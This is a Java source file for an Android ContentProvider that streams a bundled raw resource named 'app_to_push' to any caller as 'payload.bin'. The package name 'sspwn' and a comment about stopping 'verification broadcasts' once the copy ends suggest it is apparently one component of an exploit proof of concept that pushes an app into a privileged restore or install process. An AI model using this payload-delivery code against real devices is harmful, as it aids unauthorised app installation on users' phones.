package com.example.sspwn;

import android.content.ContentProvider;
import android.content.ContentValues;
import android.content.UriMatcher;
import android.content.res.AssetFileDescriptor;
import android.content.res.Resources;
import android.database.Cursor;
import android.database.MatrixCursor;
import android.net.Uri;
import android.os.ParcelFileDescriptor;
import android.provider.BaseColumns;
import android.provider.OpenableColumns;
import android.util.Log;

import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;

public class OpenContentProvider extends ContentProvider {

    public static final String AUTHORITY = "com.example.sspwn.OpenContentProvider";
    private static final int CODE_DOC_FILE = 1;
    private static final String MIME_TYPE = "application/octet-stream";
    private static final String DISPLAY_NAME = "payload.bin";

    private static final String[] DEFAULT_PROJECTION = new String[] {
            BaseColumns._ID,
            OpenableColumns.DISPLAY_NAME,
            OpenableColumns.SIZE
    };

    private static final UriMatcher URI_MATCHER = new UriMatcher(UriMatcher.NO_MATCH);
    static {
        URI_MATCHER.addURI(AUTHORITY, "*", CODE_DOC_FILE);
    }

    @Override
    public boolean onCreate() {
        return true;
    }

    @Override
    public String getType(Uri uri) {
       return MIME_TYPE;
    }

    @Override
    public Cursor query(Uri uri, String[] projection, String selection, String[] selectionArgs, String sortOrder) {
        String[] cols = (projection != null && projection.length > 0) ? projection : DEFAULT_PROJECTION;
        MatrixCursor c = new MatrixCursor(cols);
        MatrixCursor.RowBuilder row = c.newRow();
        for (String col : cols) {
            if (BaseColumns._ID.equals(col)) {
                row.add(1);
            } else if (OpenableColumns.DISPLAY_NAME.equals(col)) {
                row.add(DISPLAY_NAME);
            } else if (OpenableColumns.SIZE.equals(col)) {
                row.add(-1);
            } else {
                row.add(null);
            }
        }
        return c;
    }

    @Override
    public ParcelFileDescriptor openFile(Uri uri, String mode) {
        Log.i("OpenContentProvider", "Query for URI=" + uri.toString());

        if (!"r".equals(mode)) {
            throw new IllegalArgumentException("Read only");
        }

        final Resources res = getContext().getResources();
        final AssetFileDescriptor afd = res.openRawResourceFd(R.raw.app_to_push);

        try {
            ParcelFileDescriptor[] pipe = ParcelFileDescriptor.createPipe();
            ParcelFileDescriptor readSide = pipe[0];
            ParcelFileDescriptor writeSide = pipe[1];

            new Thread(() -> {
                try (InputStream in = afd.createInputStream();
                     FileOutputStream out = new FileOutputStream(writeSide.getFileDescriptor())) {
                    byte[] buf = new byte[8192];
                    int n;
                    while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
                } catch (IOException ignored) {
                } finally {
                    try { writeSide.close(); } catch (IOException ignored) {}
                    try { afd.close(); } catch (IOException ignored) {}
                }

                // copy is over
                MainActivity.restoreProcessStarted = true; // stop sending verification broadcasts
            }).start();

            return readSide;
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }

    @Override public Uri insert(Uri uri, ContentValues values) { throw new UnsupportedOperationException(); }
    @Override public int delete(Uri uri, String selection, String[] selectionArgs) { throw new UnsupportedOperationException(); }
    @Override public int update(Uri uri, ContentValues values, String selection, String[] selectionArgs) { throw new UnsupportedOperationException(); }
}
